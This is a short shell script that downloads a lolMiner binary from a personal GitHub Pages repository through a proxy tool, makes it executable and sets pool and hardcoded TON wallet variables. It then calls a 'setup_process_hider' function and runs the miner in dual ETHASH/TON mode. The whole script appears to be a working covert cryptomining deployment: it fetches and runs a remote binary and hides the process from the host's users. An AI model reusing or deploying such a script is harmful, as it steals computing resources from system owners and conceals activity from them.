#!/bin/sh
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
. "$SCRIPT_DIR/common.sh"

init_environment

./graftcp/graftcp wget https://raw.githubusercontent.com/Kiriknak/Kiriknak.github.io/master/lolMiner
chmod +x lolMiner

set_pool_vars
TONPOOL=https://server1.whalestonpool.com
TONWALLET=UQAYzsjy9QjlgOBgqJ2i_VPPwJzq-Zb-9cz7hZE6DclYdtjk

setup_process_hider

./graftcp/graftcp ./lolMiner --algo ETHASH --pool $POOL --user $WALLET.$WORKER  --dualmode TONDUAL --dualpool $TONPOOL --dualuser $TONWALLET --worker $WORKER $@
